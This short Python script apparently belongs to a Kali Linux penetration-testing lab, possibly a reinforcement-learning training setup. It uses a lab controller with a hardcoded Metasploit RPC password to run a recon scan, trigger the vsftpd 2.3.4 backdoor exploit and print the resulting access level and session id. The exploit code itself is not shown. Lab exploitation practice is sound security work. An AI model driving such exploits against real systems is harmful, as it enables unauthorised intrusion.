import sys
sys.path.insert(0, "/home/kali/rl-lab-reel")
from lab_controller import LabController

ctrl = LabController(msf_password="labpass123")
print(">>> recon d'abord...")
print(ctrl.recon_scan())
print(">>> exploit_vsftpd_234 (via msfrpcd)...")
r = ctrl.exploit_vsftpd_234()
print("result:", r)
print("access_level:", ctrl.access_level)
print("session_id:", ctrl.session_id)
